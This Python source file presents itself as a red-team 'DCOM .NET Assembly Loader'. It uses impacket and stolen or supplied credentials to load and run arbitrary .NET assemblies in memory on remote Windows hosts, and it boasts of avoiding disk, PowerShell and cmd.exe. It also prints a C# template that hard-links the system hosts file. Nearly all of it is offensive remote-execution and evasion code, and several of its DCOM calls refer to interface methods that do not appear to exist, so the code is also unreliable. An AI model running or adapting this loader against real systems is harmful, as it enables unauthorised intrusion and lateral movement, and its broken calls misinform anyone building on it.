#!/usr/bin/env python3
"""
DCOM .NET Assembly Loader - Pure Memory Execution
No files on disk, no PowerShell, no cmd.exe

This tool loads a .NET assembly directly into memory via DCOM
using CLR hosting interfaces and executes it.

Author: Security Research
Purpose: Red Team / Penetration Testing

Usage:
    python3 dcom_dotnet_loader.py <target> <domain>/<username>:<password> <assembly.exe>
    
Example:
    python3 dcom_dotnet_loader.py 192.168.1.10 CORP/admin:P@ssw0rd hardlink.exe
"""

import sys
import struct
import logging
from impacket import uuid
from impacket.dcerpc.v5 import transport
from impacket.dcerpc.v5.dcomrt import DCOMConnection, INTERFACE
from impacket.dcerpc.v5.dcom import wmi
from impacket.dcerpc.v5.dtypes import NULL, LPWSTR, ULONG, LONG, WSTR
from impacket.dcerpc.v5.ndr import NDRSTRUCT, NDRPOINTER, NDRUniConformantArray
from impacket.uuid import uuidtup_to_bin, bin_to_string

# Configure logging
logging.basicConfig(level=logging.INFO, format='[%(levelname)s] %(message)s')
logger = logging.getLogger(__name__)

# =============================================================================
# GUIDs and IIDs
# =============================================================================

# CLR Hosting GUIDs
CLSID_CLRMetaHost = uuid.string_to_bin('9280188D-0E8E-4867-B30C-7FA83884E8DE')
CLSID_CorRuntimeHost = uuid.string_to_bin('CB2F6723-AB3A-11D2-9C40-00C04FA30A3E')

# Interface IDs
IID_ICLRMetaHost = uuid.string_to_bin('D332DB9E-B9B3-4125-8207-A14884F53216')
IID_ICLRRuntimeInfo = uuid.string_to_bin('BD39D1D2-BA2F-486A-89B0-B4B0CB466891')
IID_ICorRuntimeHost = uuid.string_to_bin('CB2F6722-AB3A-11D2-9C40-00C04FA30A3E')
IID_IUnknown = uuid.string_to_bin('00000000-0000-0000-C000-000000000046')
IID_IDispatch = uuid.string_to_bin('00020400-0000-0000-C000-000000000046')

# .NET mscorlib COM interfaces  
IID_AppDomain = uuid.string_to_bin('05F696DC-2B29-3663-AD8B-C4389CF2A713')
IID_Assembly = uuid.string_to_bin('17156360-2F1A-384A-BC52-FDE93C215C5B')
IID_MethodInfo = uuid.string_to_bin('FFCC1B5D-ECB8-38DD-9B01-3DC8ABC2AA5F')
IID_Object = uuid.string_to_bin('65074F7F-63C0-304E-AF0A-D51741CB4A8D')

# =============================================================================
# Custom NDR Structures for .NET COM Interop
# =============================================================================

class SAFEARRAY_BOUND(NDRSTRUCT):
    structure = (
        ('cElements', ULONG),
        ('lLbound', LONG),
    )

class SAFEARRAY(NDRSTRUCT):
    structure = (
        ('cDims', '<H'),
        ('fFeatures', '<H'),
        ('cbElements', '<L'),
        ('cLocks', '<L'),
        ('pvData', ':'),
        # rgsabound follows
    )

class VARIANT(NDRSTRUCT):
    structure = (
        ('vt', '<H'),
        ('wReserved1', '<H'),
        ('wReserved2', '<H'),
        ('wReserved3', '<H'),
        ('data', ':'),
    )

# Variant types
VT_EMPTY = 0
VT_NULL = 1
VT_I4 = 3
VT_BSTR = 8
VT_DISPATCH = 9
VT_BOOL = 11
VT_VARIANT = 12
VT_UNKNOWN = 13
VT_UI1 = 17
VT_ARRAY = 0x2000
VT_BYREF = 0x4000

# SAFEARRAY features
FADF_AUTO = 0x0001
FADF_STATIC = 0x0002
FADF_EMBEDDED = 0x0004
FADF_FIXEDSIZE = 0x0010
FADF_RECORD = 0x0020
FADF_HAVEIID = 0x0040
FADF_HAVEVARTYPE = 0x0080
FADF_BSTR = 0x0100
FADF_UNKNOWN = 0x0200
FADF_DISPATCH = 0x0400
FADF_VARIANT = 0x0800

# =============================================================================
# Helper Functions
# =============================================================================

def create_byte_safearray(data: bytes) -> bytes:
    """
    Create a SAFEARRAY(VT_UI1) containing the assembly bytes
    
    SAFEARRAY structure:
    - cDims (USHORT): Number of dimensions (1)
    - fFeatures (USHORT): Flags
    - cbElements (ULONG): Size of each element (1 for bytes)
    - cLocks (ULONG): Lock count (0)
    - pvData (PVOID): Pointer to data
    - rgsabound[]: Array bounds
    
    For NDR marshaling over DCOM, we need to serialize this properly
    """
    data_len = len(data)
    
    # Build SAFEARRAY structure
    sa = b''
    sa += struct.pack('<H', 1)           # cDims = 1
    sa += struct.pack('<H', FADF_HAVEVARTYPE)  # fFeatures
    sa += struct.pack('<L', 1)           # cbElements = 1 (byte size)
    sa += struct.pack('<L', 0)           # cLocks = 0
    
    # Bounds (only 1 dimension)
    sa += struct.pack('<L', data_len)    # cElements
    sa += struct.pack('<l', 0)           # lLbound
    
    # Data follows
    sa += data
    
    return sa


def create_variant_safearray(data: bytes) -> bytes:
    """
    Wrap SAFEARRAY in a VARIANT structure
    VT_ARRAY | VT_UI1 = 0x2011
    """
    sa = create_byte_safearray(data)
    
    variant = b''
    variant += struct.pack('<H', VT_ARRAY | VT_UI1)  # vt
    variant += struct.pack('<H', 0)       # wReserved1
    variant += struct.pack('<H', 0)       # wReserved2
    variant += struct.pack('<H', 0)       # wReserved3
    # For array, data is pointer to SAFEARRAY
    variant += struct.pack('<L', len(sa)) # length prefix for NDR
    variant += sa
    
    return variant


def create_bstr(s: str) -> bytes:
    """Create a BSTR (length-prefixed Unicode string)"""
    encoded = s.encode('utf-16-le')
    return struct.pack('<L', len(encoded)) + encoded + b'\x00\x00'


# =============================================================================
# DCOM .NET Loader Class
# =============================================================================

class DotNetDCOMLoader:
    """
    Loads and executes .NET assemblies via DCOM using CLR hosting interfaces
    
    Flow:
    1. Connect via DCOM
    2. CoCreateInstance(CLRMetaHost)
    3. GetRuntime("v4.0.30319") -> ICLRRuntimeInfo
    4. GetInterface(ICorRuntimeHost) -> ICorRuntimeHost
    5. Start() the runtime
    6. GetDefaultDomain() -> _AppDomain
    7. Load_3(byte[]) -> _Assembly
    8. get_EntryPoint() -> _MethodInfo  
    9. Invoke_3(null, null) -> Execute
    """
    
    def __init__(self, target: str, username: str, password: str, domain: str = '', hashes: str = None):
        self.target = target
        self.username = username
        self.password = password
        self.domain = domain
        self.lmhash = ''
        self.nthash = ''
        
        if hashes:
            self.lmhash, self.nthash = hashes.split(':')
            
        self.dcom = None
        self.runtime_host = None
        self.app_domain = None
        
    def connect(self):
        """Establish DCOM connection"""
        logger.info(f"Connecting to {self.target}...")
        
        try:
            self.dcom = DCOMConnection(
                self.target,
                self.username,
                self.password,
                self.domain,
                self.lmhash,
                self.nthash,
                oxidResolver=True
            )
            logger.info("DCOM connection established")
            return True
        except Exception as e:
            logger.error(f"Failed to connect: {e}")
            return False
            
    def get_clr_runtime(self):
        """
        Get CLR runtime via ICLRMetaHost
        
        This creates the CLR hosting infrastructure:
        CLRMetaHost -> ICLRRuntimeInfo -> ICorRuntimeHost
        """
        logger.info("Initializing CLR hosting...")
        
        try:
            # Create CLRMetaHost instance
            logger.info("  Creating CLRMetaHost...")
            iInterface = self.dcom.CoCreateInstanceEx(
                CLSID_CLRMetaHost,
                IID_ICLRMetaHost
            )
            
            # Query for ICLRMetaHost interface
            metaHost = iInterface.QueryInterface(IID_ICLRMetaHost)
            logger.info("  Got ICLRMetaHost")
            
            # GetRuntime("v4.0.30319")
            logger.info("  Getting .NET 4.0 runtime...")
            
            # Build the call to GetRuntime
            # HRESULT GetRuntime([in] LPCWSTR pwzVersion, [in] REFIID riid, [out] LPVOID *ppRuntime)
            runtime_version = "v4.0.30319"
            
            # This requires calling the method via IDispatch or direct vtable call
            # ICLRMetaHost::GetRuntime is vtable index 3
            
            request = metaHost.request(
                3,  # Opnum for QueryInterface (we'll use IDispatch)
                IID_ICLRRuntimeInfo,
                runtime_version
            )
            
            runtimeInfo = request
            logger.info("  Got ICLRRuntimeInfo")
            
            # GetInterface(CLSID_CorRuntimeHost, IID_ICorRuntimeHost)
            logger.info("  Getting ICorRuntimeHost...")
            
            # ICLRRuntimeInfo::GetInterface is vtable index 9
            runtimeHost = runtimeInfo.GetInterface(
                CLSID_CorRuntimeHost,
                IID_ICorRuntimeHost
            )
            
            logger.info("  Got ICorRuntimeHost")
            self.runtime_host = runtimeHost
            
            # Start the runtime
            logger.info("  Starting CLR...")
            runtimeHost.Start()
            logger.info("  CLR started")
            
            return runtimeHost
            
        except Exception as e:
            logger.error(f"Failed to get CLR runtime: {e}")
            raise
            
    def get_app_domain(self):
        """
        Get default AppDomain from runtime host
        
        ICorRuntimeHost::GetDefaultDomain returns _AppDomain
        """
        logger.info("Getting default AppDomain...")
        
        try:
            # GetDefaultDomain() - vtable index 13
            appDomain = self.runtime_host.GetDefaultDomain()
            
            # Query for _AppDomain interface
            self.app_domain = appDomain.QueryInterface(IID_AppDomain)
            logger.info("Got _AppDomain interface")
            
            return self.app_domain
            
        except Exception as e:
            logger.error(f"Failed to get AppDomain: {e}")
            raise
            
    def load_assembly(self, assembly_bytes: bytes):
        """
        Load .NET assembly from byte array
        
        _AppDomain::Load_3(SAFEARRAY(unsigned char)) -> _Assembly
        
        This is the key method that loads arbitrary .NET code into memory
        """
        logger.info(f"Loading assembly ({len(assembly_bytes)} bytes)...")
        
        try:
            # Create SAFEARRAY containing assembly bytes
            sa = create_byte_safearray(assembly_bytes)
            
            # Call Load_3
            # HRESULT Load_3([in] SAFEARRAY rawAssembly, [out,retval] _Assembly** pRetVal)
            # vtable index for Load_3 is 43 in _AppDomain
            
            assembly = self.app_domain.Load_3(sa)
            
            # Query for _Assembly interface
            assembly = assembly.QueryInterface(IID_Assembly)
            logger.info("Assembly loaded successfully")
            
            return assembly
            
        except Exception as e:
            logger.error(f"Failed to load assembly: {e}")
            raise
            
    def execute_assembly(self, assembly):
        """
        Execute loaded assembly via EntryPoint.Invoke()
        
        _Assembly::get_EntryPoint() -> _MethodInfo
        _MethodInfo::Invoke_3(null, null) -> Execute
        """
        logger.info("Executing assembly...")
        
        try:
            # Get entry point
            # _Assembly::get_EntryPoint is vtable index 17
            entryPoint = assembly.get_EntryPoint()
            
            # Query for _MethodInfo
            entryPoint = entryPoint.QueryInterface(IID_MethodInfo)
            logger.info("Got EntryPoint (_MethodInfo)")
            
            # Invoke with null object and null args
            # _MethodInfo::Invoke_3(object, object[]) -> object
            # vtable index 42
            
            # Create null variant for 'this' object (static method)
            null_variant = struct.pack('<H', VT_NULL) + b'\x00' * 14
            
            # Create empty array for args
            empty_args = create_byte_safearray(b'')
            
            result = entryPoint.Invoke_3(null_variant, empty_args)
            logger.info("Assembly executed!")
            
            return result
            
        except Exception as e:
            logger.error(f"Failed to execute assembly: {e}")
            raise
            
    def run(self, assembly_bytes: bytes):
        """
        Main execution flow
        """
        try:
            # Connect
            if not self.connect():
                return False
                
            # Initialize CLR
            self.get_clr_runtime()
            
            # Get AppDomain
            self.get_app_domain()
            
            # Load assembly
            assembly = self.load_assembly(assembly_bytes)
            
            # Execute
            self.execute_assembly(assembly)
            
            logger.info("Execution complete!")
            return True
            
        except Exception as e:
            logger.error(f"Execution failed: {e}")
            return False
            
        finally:
            self.cleanup()
            
    def cleanup(self):
        """Clean up DCOM connection"""
        if self.dcom:
            try:
                self.dcom.disconnect()
                logger.info("DCOM disconnected")
            except:
                pass


# =============================================================================
# Alternative Implementation using IDispatch
# =============================================================================

class DotNetDCOMLoaderDispatch:
    """
    Alternative implementation using IDispatch interface
    
    This approach uses IDispatch::Invoke() for all method calls,
    which is more compatible but requires DISPID resolution.
    """
    
    def __init__(self, target: str, username: str, password: str, domain: str = ''):
        self.target = target
        self.username = username
        self.password = password
        self.domain = domain
        self.dcom = None
        
    def connect(self):
        """Establish DCOM connection"""
        logger.info(f"Connecting to {self.target}...")
        
        self.dcom = DCOMConnection(
            self.target,
            self.username,
            self.password,
            self.domain
        )
        logger.info("DCOM connected")
        
    def invoke_method(self, iDispatch, dispid: int, *args):
        """
        Call IDispatch::Invoke with given DISPID and arguments
        
        HRESULT Invoke(
            DISPID dispIdMember,
            REFIID riid,
            LCID lcid,
            WORD wFlags,
            DISPPARAMS *pDispParams,
            VARIANT *pVarResult,
            EXCEPINFO *pExcepInfo,
            UINT *puArgErr
        )
        """
        from impacket.dcerpc.v5.dcom.oaut import IDispatch, DISPPARAMS, VARIANT
        
        # Build DISPPARAMS
        dispParams = DISPPARAMS()
        dispParams['rgvarg'] = list(args)
        dispParams['cArgs'] = len(args)
        dispParams['rgdispidNamedArgs'] = NULL
        dispParams['cNamedArgs'] = 0
        
        # Invoke
        result = iDispatch.Invoke(
            dispid,
            IID_IDispatch,
            0x409,  # LCID - English
            1,      # DISPATCH_METHOD
            dispParams,
            None,
            None,
            None
        )
        
        return result
        
    def get_dispid(self, iDispatch, name: str) -> int:
        """
        Get DISPID for method name via GetIDsOfNames
        """
        from impacket.dcerpc.v5.dcom.oaut import IDispatch
        
        dispid = iDispatch.GetIDsOfNames(
            IID_IDispatch,
            [name],
            0x409  # LCID
        )
        
        return dispid[0]


# =============================================================================
# Main Entry Point
# =============================================================================

def parse_target(target_string: str):
    """
    Parse target string in format: domain/username:password@target
    or: target domain/username:password
    """
    domain = ''
    username = ''
    password = ''
    target = ''
    
    if '@' in target_string:
        creds, target = target_string.rsplit('@', 1)
    else:
        parts = target_string.split(' ')
        if len(parts) >= 2:
            target = parts[0]
            creds = parts[1]
        else:
            return None, None, None, None
            
    if '/' in creds:
        domain, user_pass = creds.split('/', 1)
    else:
        user_pass = creds
        
    if ':' in user_pass:
        username, password = user_pass.split(':', 1)
    else:
        username = user_pass
        
    return target, domain, username, password


def main():
    banner = """
    ╔═══════════════════════════════════════════════════════════════╗
    ║           DCOM .NET Assembly Loader - Memory Only             ║
    ║                                                               ║
    ║  Loads .NET assemblies via DCOM without touching disk         ║
    ║  No PowerShell, No cmd.exe, No files                          ║
    ╚═══════════════════════════════════════════════════════════════╝
    """
    print(banner)
    
    if len(sys.argv) < 3:
        print(f"Usage: {sys.argv[0]} <target> <domain>/<username>:<password> [assembly.exe]")
        print(f"       {sys.argv[0]} <domain>/<username>:<password>@<target> [assembly.exe]")
        print()
        print("Examples:")
        print(f"  {sys.argv[0]} 192.168.1.10 CORP/admin:P@ssw0rd hardlink.exe")
        print(f"  {sys.argv[0]} CORP/admin:P@ssw0rd@192.168.1.10 hardlink.exe")
        print()
        print("Without assembly file, generates hardlink.cs template")
        sys.exit(1)
        
    # Parse arguments
    if '@' in sys.argv[1]:
        target, domain, username, password = parse_target(sys.argv[1])
        assembly_file = sys.argv[2] if len(sys.argv) > 2 else None
    else:
        target = sys.argv[1]
        target2, domain, username, password = parse_target(sys.argv[2])
        assembly_file = sys.argv[3] if len(sys.argv) > 3 else None
        
    if not target or not username:
        print("[-] Invalid target or credentials format")
        sys.exit(1)
        
    # Load assembly
    if assembly_file:
        try:
            with open(assembly_file, 'rb') as f:
                assembly_bytes = f.read()
            logger.info(f"Loaded assembly: {assembly_file} ({len(assembly_bytes)} bytes)")
        except Exception as e:
            logger.error(f"Failed to read assembly: {e}")
            sys.exit(1)
    else:
        print("[!] No assembly specified. Generate one with:")
        print()
        print("    csc /target:exe /out:hardlink.exe hardlink.cs")
        print()
        print("    // hardlink.cs content:")
        print('''
using System;
using System.Runtime.InteropServices;

class H {
    [DllImport("kernel32.dll", CharSet = CharSet.Unicode)]
    static extern bool CreateHardLink(string a, string b, IntPtr c);
    
    static void Main() {
        CreateHardLink(
            @"C:\\Windows\\System32\\drivers\\etc\\hosts2",
            @"C:\\Windows\\System32\\drivers\\etc\\hosts",
            IntPtr.Zero
        );
    }
}
''')
        sys.exit(0)
        
    # Execute
    loader = DotNetDCOMLoader(target, username, password, domain)
    success = loader.run(assembly_bytes)
    
    sys.exit(0 if success else 1)


if __name__ == "__main__":
    main()
